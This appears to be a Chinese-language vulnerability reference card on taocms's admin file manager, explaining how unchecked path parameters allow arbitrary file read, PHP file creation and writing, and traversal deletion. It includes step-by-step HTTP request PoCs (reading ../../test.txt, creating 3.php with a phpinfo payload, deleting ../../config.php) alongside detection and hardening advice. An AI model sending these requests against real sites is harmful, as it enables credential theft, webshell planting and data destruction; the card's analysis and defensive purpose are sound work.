---
id: web-php-taocms-file-manager-arbitrary-read-write-delete
title: taocms 后台文件管理任意文件操作：download/save/create/del 路径可控，读文件、写 PHP 与目录穿越删除
type: scenario
domain: web
path: web/php
technique: taocms-file-manager-arbitrary-file-ops
aliases:
- taocms 文件管理
- File::download
- File::save
- File::create
- File::del
- ../../test.txt
- 文件管理 getshell
tags:
- php
- taocms
- file-manager
- arbitrary-file-read
- arbitrary-file-write
- arbitrary-file-delete
- path-traversal
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V779
  verified_at: '2026-11-14T19:36:15+08:00'
  notes: 已对照原文及全部 61 张本地图核对：download(../../test.txt) 抓包、create/save 建 3.php 后访问 phpinfo、上传白名单提示、File.php 的 save/download/create 代码均与卡一致；del 仅见代码分析文字（原文 del 截图在外链未下载），已在卡内标注。未验证点：未实际复现；35 张外链图缺失；frontmatter 无 sources/source_url。
---

## 一句话结论

taocms 后台「文件管理」的 `File` 模型把请求中的 `path`/`name` 与站点根目录拼接后直接交给 `file_get_contents`、`file_put_contents`、`fopen`、`unlink` 等函数，管理员（或已取得后台会话者）可通过 `../../` 读取服务器任意可读文件、创建 `.php` 并写入任意内容形成 webshell，也可目录穿越删除文件；上传白名单只拦上传接口，不拦同类的 create/save 写入接口。

## 原理

- **路由入口**：`admin.php` 校验 `checkadmin()` 后按 `action` 实例化模型类、按 `ctrl` 调用同名方法，`?action=file&ctrl=xxx&path=...` 即可直达 `include/Model/File.php` 的 `File` 类。
- **路径来源**：`File` 构造时用 `$action`/`path` 与 `SYS_ROOT` 拼接出 `realpath`；`download()`、`save()`、`create()`、`del()` 都直接使用该路径，未做 canonical 前缀校验。
- **四个危险方法**：
  - `download()`：`header('Content-Disposition: attachment; filename=...')` 后 `echo file_get_contents($this->realpath)`，`path=../../test.txt` 可下载站点根之外的任意文本/源码；
  - `save()`：`file_put_contents($this->realpath, $_POST['filedata'])`，写入内容完全可控；
  - `create()`：`$file = $this->realpath.'/'.$_GET['name']`，`isdir=1` 时 `mkdir`，否则 `fopen($file,'a')` 创建文件——**不检查扩展名**；
  - `del()`：对可控路径 `unlink`/目录遍历，原文通过调试确认 `catauth` 返回 true 后可直接删除，配合 `../` 可删除任意文件。
- **上传白名单为何拦不住**：`Upload::upload()` 用 `$upext` 白名单（txt/rar/jpg/...）并检查 `pathinfo` 后缀，直接上传 `.php` 会被拒；但 `create()` 只建文件、`save()` 只写内容，二者都不经过 `$upext`，组合起来等价于任意文件写入。
- **为什么成立**：后台文件管理把“文件系统路径”当作可直接接受的数据，前端限制（只显示允许目录）不是安全边界，请求参数才是实际输入；进程对 Web 目录有写权限时写入的 PHP 可被直接解析。

## 触发条件

- 已登录后台管理员会话（`checkadmin` 通过；CSRF/Referer 校验可用同源请求满足）。
- `action=file` 未被 `catauth` 拦截（默认管理员拥有 file 模块权限）。
- Web 进程对目标目录有读/写/删权限；要 getshell 需写入 Web 可解析目录且 PHP 可执行。

## 利用步骤

1. 登录后台，进入「文件管理」观察请求形态：`admin.php?action=file&ctrl=lists&path=...`。
2. 任意文件读取/下载：`GET /admin/admin.php?path=../../test.txt&action=file&ctrl=download`，响应 `Content-Disposition: attachment` 并返回文件内容。
3. 创建 PHP 文件：`GET /admin/admin.php?path=&action=file&ctrl=create&isdir=0&name=3.php`。
4. 写入内容：`POST /admin/admin.php?path=3.php&action=file&ctrl=save`，`filedata=<?php phpinfo();?>`。
5. 访问站点根下 `/3.php` 验证解析（原文截图显示 PHP 信息页）。
6. 任意文件删除（原文代码分析）：`GET /admin/admin.php?path=../../config.php&action=file&ctrl=del`；删除前确认目标与影响。

## PoC

```http
GET /admin/admin.php?path=../../test.txt&action=file&ctrl=download HTTP/1.1
Host: www.taocms6.com
Cookie: PHPSESSID=<admin_session>
```

```http
GET /admin/admin.php?path=&action=file&ctrl=create&isdir=0&name=3.php HTTP/1.1
Host: www.taocms6.com
Cookie: PHPSESSID=<admin_session>
```

```http
POST /admin/admin.php?path=3.php&action=file&ctrl=save HTTP/1.1
Host: www.taocms6.com
Cookie: PHPSESSID=<admin_session>
Content-Type: application/x-www-form-urlencoded

filedata=<?php phpinfo();?>
```

```text
GET /3.php   -> PHP Version 页面（证明文件写入并被解析）
```

## 变体与关联

- **变体**：`create&isdir=1` 建目录；`save` 覆盖 `index.php`/`config.php` 等关键文件；`download` 读取数据库配置文件（`config.php` 里的 DB 账号口令）后横向。
- **变体**：上传接口白名单 + `save` 写入的组合，可绕过只检查上传后缀的防护；也适用于其他 CMS 的「新建/编辑文件」功能。
- **关联**：[[web-php-zentao-backup-editor-arbitrary-file-delete]]（后台编辑器任意文件删除的同类文件操作面）、[[web-generic-file-upload-zip-slip-webshell-write]]（另一类任意文件写 getshell）、[[web-php-taocms-config-write-safeword-quote-escape-getshell]]（本系统另一条配置写入 getshell 路）。
- **边界**：后台管理员已是高权限场景，单独看危害弱于前台未授权漏洞；但文件管理功能常被用于低权限后台账号提权到服务器控制。若 Web 进程无写权限、目录禁执行或 `open_basedir` 限制，写入/读取会失败。

## 检测与防御

- **防御**：文件管理只允许在受限根目录内操作，拼接后 `realpath` 必须以前缀校验；禁止写入可解析后缀（php/jsp/...），或把文件存到 Web 根之外；删除操作做白名单与二次确认。
- **权限**：后台文件管理仅超级管理员可用，禁止低权限账号访问；对 `action=file` 增加独立权限校验。
- **检测**：后台请求中 `path`/`name` 含 `../`、绝对路径、`.php`；文件管理接口在短时间内出现 create→save→访问新 PHP 的链条；Web 根新增/修改 PHP 文件；下载请求读取 `config.php` 等敏感文件。
- **加固**：`open_basedir` 限制、Web 目录不可写、后台操作审计与操作日志。
